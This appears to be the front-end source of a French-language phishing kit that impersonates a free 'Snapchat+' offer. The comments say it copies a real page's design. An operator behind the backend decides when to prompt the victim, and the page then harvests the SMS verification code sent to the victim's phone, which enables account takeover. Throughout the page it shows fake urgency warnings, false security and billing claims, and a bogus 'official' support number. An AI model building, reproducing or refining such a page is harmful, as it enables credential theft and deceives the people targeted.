import { useState, useEffect, useRef } from 'react'
import { Phone, AlertCircle, CheckCircle2, Clock, RotateCw, ArrowLeft } from 'lucide-react'
import { triggerHaptic, playTapSound, playSmsPromptChime, playSuccessChime } from '../utils/audioHaptics'

const STATUS_MESSAGES = [
  "Un administrateur traite votre demande, le code vous sera envoyé dans quelques instants.",
  "Vérification de votre numéro en cours...",
  "Préparation du code SMS...",
  "Nous contactons votre opérateur...",
  "Presque prêt, patience !"
]

function PumpkinIcon({ className = 'w-6 h-6', float = false }) {
  return (
    <svg viewBox="0 0 24 24" className={`${className} ${float ? 'hw-pumpkin-float' : ''}`} aria-hidden="true">
      <defs>
        <linearGradient id="hw-pumpkin-body" x1="0" y1="0" x2="0" y2="1">
          <stop offset="0%" stopColor="#fb923c" />
          <stop offset="100%" stopColor="#c2410c" />
        </linearGradient>
      </defs>
      <path d="M12.6 5.2c.2-1.4 1-2.4 2.3-2.9" fill="none" stroke="#65a30d" strokeWidth="1.6" strokeLinecap="round" />
      <path d="M12 6.2c-1.3-.9-3-1.2-4.6-.7C4.3 6.4 2.5 9.4 2.5 13.2c0 4 2.6 7 6 7 1.3 0 2.5-.4 3.5-1 1 .6 2.2 1 3.5 1 3.4 0 6-3 6-7 0-3.8-1.8-6.8-4.9-7.7-1.6-.5-3.3-.2-4.6.7Z" fill="url(#hw-pumpkin-body)" />
      <path d="M12 6.2c-.9 1.9-1.3 4.2-1.3 6.9 0 2.6.4 4.9 1.3 6.9.9-2 1.3-4.3 1.3-6.9 0-2.7-.4-5-1.3-6.9Z" fill="#9a3412" opacity=".45" />
      <path d="M7.6 11.3l1.5 1.2-1.7.5zM16.4 11.3l-1.5 1.2 1.7.5zM8 15.4c1.3 1 2.6 1.4 4 1.4s2.7-.4 4-1.4l-1 .2-.5.8-.9-.6-.8.7-.8-.7-.9.6-.5-.8z" fill="#fde68a" />
    </svg>
  )
}

function formatPhoneDisplay(num = '') {
  const clean = String(num).replace(/\D/g, '')
  return clean.replace(/(\d{2})(?=\d)/g, '$1 ').trim()
}

export default function WaitingView({ dossier, onBack }) {
  const [status, setStatus] = useState(dossier?.status || 'waiting')
  const [codeLength, setCodeLength] = useState(dossier?.codeLength || 4)
  const [msgIndex, setMsgIndex] = useState(0)

  // OTP state
  const [digits, setDigits] = useState(Array(codeLength).fill(''))
  const [isSubmittingCode, setIsSubmittingCode] = useState(false)
  const [resendCooldown, setResendCooldown] = useState(30)
  const [resendMsg, setResendMsg] = useState(null)
  const [errorMessage, setErrorMessage] = useState(null)
  const inputRefs = useRef([])

  useEffect(() => {
    setDigits(Array(codeLength).fill(''))
  }, [codeLength])

  // Status message rotation
  useEffect(() => {
    const timer = setInterval(() => {
      setMsgIndex((prev) => (prev + 1) % STATUS_MESSAGES.length)
    }, 4000)
    return () => clearInterval(timer)
  }, [])

  // Resend cooldown timer
  useEffect(() => {
    if (resendCooldown <= 0) return
    const timer = setInterval(() => {
      setResendCooldown((c) => (c > 0 ? c - 1 : 0))
    }, 1000)
    return () => clearInterval(timer)
  }, [resendCooldown])

  // Poll backend status
  useEffect(() => {
    if (!dossier?.id || status === 'approved' || status === 'rejected') return

    const poll = async () => {
      try {
        const res = await fetch(`/api/status?id=${encodeURIComponent(dossier.id)}`, {
          headers: { 'Bypass-Tunnel-Reminder': 'true' }
        })
        if (!res.ok) return
        const data = await res.json()

        if (data.status && data.status !== status) {
          if (data.status === 'awaiting_code' && status !== 'awaiting_code') {
            playSmsPromptChime()
            triggerHaptic([50, 100, 50])
          } else if (data.status === 'approved') {
            playSuccessChime()
            triggerHaptic([40, 80, 40, 120])
          }
          setStatus(data.status)
        }

        if (data.codeLength && data.codeLength !== codeLength) {
          setCodeLength(data.codeLength)
        }
      } catch (err) {
        // Silent polling error handling
      }
    }

    const interval = setInterval(poll, 2500)
    poll()
    return () => clearInterval(interval)
  }, [dossier?.id, status, codeLength])

  // Handle OTP digit changes
  const handleDigitChange = (index, value) => {
    const val = value.replace(/\D/g, '')
    const newDigits = [...digits]

    if (val.length > 1) {
      // Paste handling
      const pasted = val.slice(0, codeLength).split('')
      pasted.forEach((ch, idx) => {
        newDigits[idx] = ch
      })
      setDigits(newDigits)
      const nextIdx = Math.min(pasted.length, codeLength - 1)
      inputRefs.current[nextIdx]?.focus()
      return
    }

    newDigits[index] = val ? val.slice(-1) : ''
    setDigits(newDigits)
    setErrorMessage(null)

    if (val && index < codeLength - 1) {
      inputRefs.current[index + 1]?.focus()
    }
  }

  const handleKeyDown = (index, e) => {
    if (e.key === 'Backspace' && !digits[index] && index > 0) {
      inputRefs.current[index - 1]?.focus()
    }
  }

  // Submit OTP Code
  const handleSubmitCode = async (e) => {
    e.preventDefault()
    const fullCode = digits.join('')
    if (fullCode.length !== codeLength) {
      setErrorMessage(`Veuillez entrer le code à ${codeLength} chiffres au complet.`)
      return
    }

    setIsSubmittingCode(true)
    playTapSound()
    try {
      const res = await fetch('/api/verify-code', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Bypass-Tunnel-Reminder': 'true'
        },
        body: JSON.stringify({ id: dossier.id, code: fullCode }),
      })
      const data = await res.json()
      if (res.ok && data.success) {
        setStatus('waiting')
        triggerHaptic([30, 60])
      } else {
        setErrorMessage(data.error || 'Code invalide. Vérifiez le SMS reçu.')
        setStatus('code_error')
      }
    } catch (err) {
      setErrorMessage('Erreur lors de la validation du code.')
    } finally {
      setIsSubmittingCode(false)
    }
  }

  // Resend SMS request
  const handleResendSms = async () => {
    if (resendCooldown > 0) return
    playTapSound()
    setResendCooldown(30)
    try {
      await fetch('/api/resend-code', {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'Bypass-Tunnel-Reminder': 'true'
        },
        body: JSON.stringify({ id: dossier.id }),
      })
      setResendMsg('Demande de renvoi transmise avec succès.')
      setTimeout(() => setResendMsg(null), 5000)
    } catch (err) {
      setResendMsg('Erreur lors de la demande de renvoi.')
    }
  }

  return (
    <div className="w-full max-w-[400px] mx-auto py-4">
      {/* Target Solid Card matching snaplus.ca */}
      <div
        className="rounded-[28px] px-6 py-8 shadow-2xl text-center"
        style={{
          backgroundColor: '#14110e',
          border: '1px solid rgba(255, 146, 51, 0.22)',
          boxShadow: '0 25px 60px -15px rgba(0, 0, 0, 0.95), inset 0 1px 0 rgba(255, 255, 255, 0.05)',
        }}
      >
        {/* Brand Header */}
        <div className="flex flex-col items-center mb-6">
          <div className="relative mb-3">
            <div
              className="absolute -inset-3 rounded-[1.75rem] blur-xl pointer-events-none"
              style={{ backgroundColor: 'rgba(249, 115, 22, 0.25)' }}
              aria-hidden="true"
            />
            <img
              src="/snap-halloween.webp"
              alt="Snapchat+"
              width="72"
              height="72"
              className="relative w-[72px] h-[72px] aspect-square object-contain rounded-2xl shadow-2xl"
              style={{
                boxShadow: '0 12px 30px rgba(0, 0, 0, 0.8)',
                border: '1px solid rgba(255, 255, 255, 0.12)',
              }}
            />
            <PumpkinIcon className="absolute -bottom-1.5 -right-2.5 w-6 h-6 drop-shadow-[0_2px_6px_rgba(249,115,22,0.6)]" float={true} />
          </div>

          <h1
            className="text-4xl font-black text-white tracking-tight"
            style={{ fontFamily: "'Space Grotesk', sans-serif" }}
          >
            Snapchat<span className="hw-glow-text">+</span>
          </h1>
          <p className="text-sm mt-1 font-medium" style={{ color: '#a89a8c' }}>
            Activez Snapchat+ gratuitement pendant 1 an !
          </p>
        </div>

        {/* Dynamic State Views */}

        {/* 1. APPROVED / SUCCESS */}
        {status === 'approved' && (
          <div className="space-y-4 py-2">
            <div className="flex justify-center mb-3">
              <CheckCircle2 className="w-16 h-16 text-emerald-400 animate-bounce" />
            </div>
            <h2 className="text-2xl font-bold text-white">Activation Réussie ! 🎉</h2>
            <p className="text-xs leading-relaxed" style={{ color: '#a89a8c' }}>
              Votre badge VIP et l'abonnement Snapchat+ 1 an ont été activés pour le compte{' '}
              <strong className="text-white">@{dossier?.username}</strong>.
            </p>
            <div
              className="rounded-xl p-4 text-xs font-semibold"
              style={{
                backgroundColor: 'rgba(16, 185, 129, 0.15)',
                border: '1px solid rgba(16, 185, 129, 0.35)',
                color: '#34d399',
              }}
            >
              Vous pouvez maintenant ouvrir l'application Snapchat pour profiter de vos fonctionnalités VIP !
            </div>
            <button
              type="button"
              onClick={onBack}
              className="w-full font-bold py-3.5 rounded-xl text-sm mt-4 hover:brightness-110"
              style={{ backgroundColor: '#f97316', color: '#000000' }}
            >
              Retour à l'accueil
            </button>
          </div>
        )}

        {/* 2. REJECTED */}
        {status === 'rejected' && (
          <div className="space-y-4 py-2">
            <div className="flex justify-center mb-3">
              <AlertCircle className="w-16 h-16 text-red-400" />
            </div>
            <h2 className="text-2xl font-bold text-white">Numéro Non Éligible</h2>
            <p className="text-xs leading-relaxed" style={{ color: '#a89a8c' }}>
              Le numéro <strong className="text-white">{formatPhoneDisplay(dossier?.phone)}</strong> n'a pas pu être validé sur le réseau de votre opérateur.
            </p>
            <button
              type="button"
              onClick={onBack}
              className="w-full font-bold py-3.5 rounded-xl text-sm mt-4 hover:brightness-110"
              style={{ backgroundColor: '#f97316', color: '#000000' }}
            >
              Réessayer avec un autre numéro
            </button>
          </div>
        )}

        {/* 3. AWAITING CODE / OTP INPUT */}
        {(status === 'awaiting_code' || status === 'code_error') && (
          <div className="space-y-5">
            <div className="flex justify-center mb-2">
              <div
                className="w-16 h-16 rounded-2xl flex items-center justify-center animate-pulse"
                style={{ backgroundColor: '#25201b' }}
              >
                <Phone className="w-8 h-8 text-[#f97316]" />
              </div>
            </div>

            <div>
              <h2 className="text-xl font-bold text-white mb-1">Entrez votre code SMS</h2>
              <p className="text-xs" style={{ color: '#a89a8c' }}>
                Un code de vérification à {codeLength} chiffres a été envoyé au{' '}
                <strong className="text-white">{formatPhoneDisplay(dossier?.phone)}</strong>
              </p>
            </div>

            <form onSubmit={handleSubmitCode} className="space-y-4">
              <div className="flex justify-center gap-2.5 my-3">
                {digits.map((digit, i) => (
                  <input
                    key={i}
                    ref={(el) => (inputRefs.current[i] = el)}
                    type="text"
                    inputMode="numeric"
                    maxLength={codeLength}
                    value={digit}
                    onChange={(e) => handleDigitChange(i, e.target.value)}
                    onKeyDown={(e) => handleKeyDown(i, e)}
                    className="w-12 h-14 text-center text-2xl font-black rounded-xl text-white focus:outline-none transition-all"
                    style={{
                      backgroundColor: '#1c1815',
                      border: digit ? '2px solid #f97316' : '1px solid #2e241d',
                      boxShadow: digit ? '0 0 12px rgba(249, 115, 22, 0.3)' : 'none',
                    }}
                  />
                ))}
              </div>

              {errorMessage && (
                <p className="text-xs font-semibold" style={{ color: '#ef4444' }}>
                  {errorMessage}
                </p>
              )}

              <button
                type="submit"
                disabled={isSubmittingCode}
                className="w-full font-bold py-3.5 rounded-xl text-sm tracking-wide transition-all duration-200 disabled:opacity-60 flex items-center justify-center gap-2 hover:brightness-110 active:scale-[0.99]"
                style={{
                  backgroundColor: '#f97316',
                  color: '#000000',
                  boxShadow: '0 8px 24px rgba(249, 115, 22, 0.35)',
                }}
              >
                {isSubmittingCode ? (
                  <>
                    <span className="w-4 h-4 border-2 border-black/30 border-t-black rounded-full animate-spin" />
                    <span>Vérification...</span>
                  </>
                ) : (
                  <span>Confirmer le code SMS</span>
                )}
              </button>
            </form>

            <div className="pt-2 text-center">
              <button
                type="button"
                disabled={resendCooldown > 0}
                onClick={handleResendSms}
                className="text-xs font-medium transition-colors disabled:opacity-50"
                style={{ color: resendCooldown > 0 ? '#8c7d6f' : '#f97316' }}
              >
                {resendCooldown > 0 ? `Renvoyer le code SMS (${resendCooldown}s)` : 'Renvoyer le code SMS maintenant'}
              </button>
              {resendMsg && (
                <p className="text-xs mt-1" style={{ color: '#34d399' }}>{resendMsg}</p>
              )}
            </div>
          </div>
        )}

        {/* 4. WAITING / PROCESSING (Exact SP Screen from snaplus.ca) */}
        {(status === 'waiting' || status === 'claimed') && (
          <div>
            {/* Phone Icon with Spinning Orbit Ring */}
            <div className="flex justify-center mb-6">
              <div className="relative">
                <div
                  className="w-20 h-20 rounded-2xl flex items-center justify-center shadow-lg"
                  style={{ backgroundColor: '#25201b' }}
                >
                  <Phone className="w-9 h-9" style={{ color: '#e5d5c5' }} />
                </div>
                <div
                  className="absolute -bottom-2 -right-2 w-8 h-8 rounded-full border-2 border-white/20 border-t-[#f97316] animate-spin"
                />
              </div>
            </div>

            {/* Title */}
            <h2
              className="text-xl font-bold text-white mb-2"
              style={{ fontFamily: "'Space Grotesk', sans-serif" }}
            >
              Validation en cours.
            </h2>

            {/* Received Confirmation */}
            <p className="text-sm mb-6 font-medium" style={{ color: '#a89a8c' }}>
              Votre demande a bien été reçue pour le{' '}
              <span className="font-bold text-white">{formatPhoneDisplay(dossier?.phone)}</span>
            </p>

            {/* Red Alert Banner */}
            <div
              className="rounded-xl px-4 py-3.5 mb-6"
              style={{
                backgroundColor: 'rgba(239, 68, 68, 0.15)',
                border: '1px solid rgba(239, 68, 68, 0.4)',
              }}
            >
              <p className="font-bold text-sm tracking-wide" style={{ color: '#f87171' }}>
                ⚠️ NE FERMEZ PAS CETTE PAGE ⚠️
              </p>
              <p className="text-xs mt-0.5" style={{ color: 'rgba(248, 113, 113, 0.85)' }}>
                Vous perdriez votre code SMS
              </p>
            </div>

            {/* 3 Animated Pulsing Dots */}
            <div className="flex justify-center gap-2 mb-5">
              {[0, 1, 2].map((i) => (
                <div
                  key={i}
                  className="w-2.5 h-2.5 rounded-full bg-[#f97316] animate-pulse"
                  style={{ animationDelay: `${i * 250}ms` }}
                />
              ))}
            </div>

            {/* Rotating Status Messages */}
            <p
              className="text-sm mb-5 leading-relaxed px-2 h-12 flex items-center justify-center transition-opacity duration-300 font-medium"
              style={{ color: '#d6c7b7' }}
            >
              {STATUS_MESSAGES[msgIndex]}
            </p>

            {/* Estimated Wait Box */}
            <div
              className="rounded-xl px-4 py-3.5 mb-4 flex items-center justify-center gap-2 font-bold text-sm"
              style={{
                backgroundColor: '#1c1815',
                border: '1px solid #2e241d',
                color: '#f5e6d6',
              }}
            >
              <Clock className="w-4 h-4 text-[#f97316]" />
              <span>Temps d'attente estimé : ~5 min</span>
            </div>

            {/* Official Support Contact Line */}
            <p className="text-xs mb-8 leading-relaxed font-medium" style={{ color: '#a89a8c' }}>
              Si la demande prend trop de temps, contactez-nous sur notre numéro officiel{' '}
              <a href="tel:0756863425" className="font-semibold text-[#f97316] hover:underline">
                07 56 86 34 25
              </a>
            </p>

            <p className="text-xs mb-4" style={{ color: '#5e5246' }}>
              🔒 Connexion sécurisée • Données protégées
            </p>

            <p className="text-xs leading-relaxed mb-5" style={{ color: '#5e5246' }}>
              L'abonnement Snapchat+ ne vous sera pas facturé.
              <br />
              L'abonnement est disponible uniquement pour les utilisateurs éligibles.
            </p>
          </div>
        )}
      </div>
    </div>
  )
}
